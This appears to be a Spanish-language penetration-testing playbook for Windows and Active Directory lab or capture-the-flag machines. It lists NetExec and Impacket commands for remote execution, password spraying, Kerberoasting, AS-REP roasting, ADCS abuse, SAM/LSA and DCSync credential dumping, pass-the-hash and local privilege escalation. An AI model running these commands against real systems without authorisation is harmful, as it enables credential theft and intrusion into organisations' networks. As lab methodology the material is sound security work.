<!-- talos-playbook tags: smb,winrm,rdp,ldap,kerberos,active-directory,windows,adcs -->
# Playbook — Windows y Active Directory (doctrina inicial)

> Estado: doctrina 2026-12 para cajas Windows; validar cada bloque en la
> primera máquina y convertirlo en material de caja. No inventar resultados:
> `nxc`/Impacket muestran estado real y credencial por servicio.

## Huella

- Puertos típicos: 445 SMB, 5985/5986 WinRM, 3389 RDP, 389/636 LDAP,
  88 Kerberos, 1433 MSSQL, 53/135/139.
- Banner SMB (`nxc smb`), dominio en LDAP, hostname NetBIOS, versión de
  Windows y si SMB signing/guest están deshabilitados.
- `nxc rdp --screenshot` y `nxc smb --shares` son reconocimiento CLI; no
  requieren abrir una ventana X.

## Rutas

- SMB: `nxc smb <ip> -u <user> -p <pass-or-file> --shares --users --groups`,
  `smbclient -L`, `rpcclient -U`.
- Antes de un spray, probar una credencial del ledger por servicio con
  `python3 "$TALOS_ROOT/scripts/cred_test.py" test --campaign . --id C-001
  --service smb://<ip>` (o `winrm://`, `rdp://`, `ldap://`). El helper lee el
  secreto de `loot/secrets/`, usa un fichero `0600` con `nxc`, respeta el
  lockout y no imprime la contraseña.
- WinRM: `nxc winrm <ip> -u <user> -p <pass-or-file> -x "whoami /all"`.
- RDP headless: `nxc rdp <ip> -u <user> -p <pass-or-file> --screenshot`;
  ejecutar con `-x "cmd"` o `-X "Get-Process"` (NetExec usa su cliente RDP,
  no abre la GUI del escritorio).
- Si el servidor tiene RDP pero no `\\tsclient` ni egress TCP, transferir con
  `tools/rdp-push` (chunks base64 por `nxc rdp -X`, `certutil`, SHA-256 y
  limpieza) antes de abrir una GUI o gastar tiempo en OCR.
- LDAP/Kerberos: `ldapsearch`, `nxc ldap`, `bloodhound-python`,
  `impacket-GetUserSPNs -request`, `impacket-GetNPUsers -no-pass`.
- Ejecución: `impacket-psexec`, `impacket-wmiexec`, `impacket-atexec`,
  `impacket-smbexec`, `nxc smb -x/-X`, `nxc winrm -x/-X`.
- Credenciales y hashes: `impacket-secretsdump`, `nxc smb --sam` o
  `--lsa`; para AD, `DCSync` solo con permiso de replicación.

## Vectores probados (checklist a validar en caja)

> Esta tabla arranca como checklist; sustituir cada fila por resultado de caja
> en cuanto se valide. Hasta entonces, tratarla como hipótesis, no como hecho.

| vector | comando / patrón | resultado esperado |
| --- | --- | --- |
| SMB sin signing | `nxc smb` y `--shares` | relay/uso de credencial si hay SMB relay |
| Credencial válida por servicio | Probar la misma en SMB, WinRM, RDP, LDAP | una puede fallar y otra aceptar (P15) |
| Password spraying | `nxc smb/winrm` con una contraseña y lista corta de usuarios | respetar lockout de AD; ver `ad_policy.py` |
| Kerberoasting | `impacket-GetUserSPNs <dominio>/<user>:<pass> -dc-ip <ip> -request` | hash TGS de cuentas de servicio |
| AS-REP roasting | `impacket-GetNPUsers -dc-ip <ip> <dominio>/ -usersfile users.txt -no-pass` | hash de usuarios sin preauth |
| ADCS | `certipy find -u <user>@<dominio> -p <pass> -dc-ip <ip>` | plantillas ESC1-8 abusables |
| RBCD/ACL | `bloodhound-python -c All -d <dominio> -u <user> -p <pass> -ns <dc>` | aristas de escalada/lateral |
| WinRM/RDP | `nxc winrm` / `nxc rdp -x` | shell o ejecución CLI |
| Hash local | `nxc smb --sam` / `secretsdump` con admin | NTLM para pass-the-hash |
| LAPS/GPP | `nxc ldap --laps`, `findstr /S cpassword` en SYSVOL | credencial local/dominio |

## Privesc conocida

- `SeImpersonate`/`SeAssignPrimaryToken`: Potato/PrintSpoofer cuando hay
  privilegios de servicio.
- Rutas de servicio sin comillas, permisos de servicio (`SERVICE_CHANGE_CONFIG`)
  y `AlwaysInstallElevated`.
- Credenciales guardadas (`cmdkey /list`), autologon y tareas programadas
  escribibles; `.config`/GPP en SYSVOL.
- ADCS (ESC1-8), Kerberoasting/AS-REP, RBCD y ACLs abusables; LAPS.
- Copias de SAM/LSA/NTDS con privilegios de backup; WES-NG y CVEs locales.
- `xp_cmdshell` en MSSQL si se alcanza 1433 con credencial administradora.

## Gotchas

- No confundir "RDP no abre ventana" con "RDP no funciona": primero
  `nxc rdp --screenshot/-x`. La GUI del escritorio solo hace falta para
  aplicaciones/kiosco que no se manejan por CLI.
- El lockout de AD es letal para un spray: leer la política (`ad_policy.py`)
  antes de reintentar y evitar `nxc` con listas grandes sin `--no-bruteforce`.
- No pasar contraseñas por argv si se puede: usar fichero 0600 o el
  `--password-file` del entorno; NetExec acepta ficheros en `-p`.
- Una credencial de dominio no es automáticamente admin local: distinguir
  `--local-auth` y dominio.
- SMB relaying y NTLM coercion requieren red/posición; no son universales.
- Un `$` en un nombre de máquina (cuenta de equipo) se escapa en shell:
  usar comillas simples.
- Un LDAP caído (`LDAPSocketOpenError`, timeout, `status_connection_error`) no
  es política de lockout ni credencial inválida: ejecutá
  `python3 "$TALOS_ROOT/scripts/target_health.py" check "$PWD"` y, si sale
  `DEGRADED`, cerrá como `TARGET_UNHEALTHY` sin crear hechos de auth fallida.
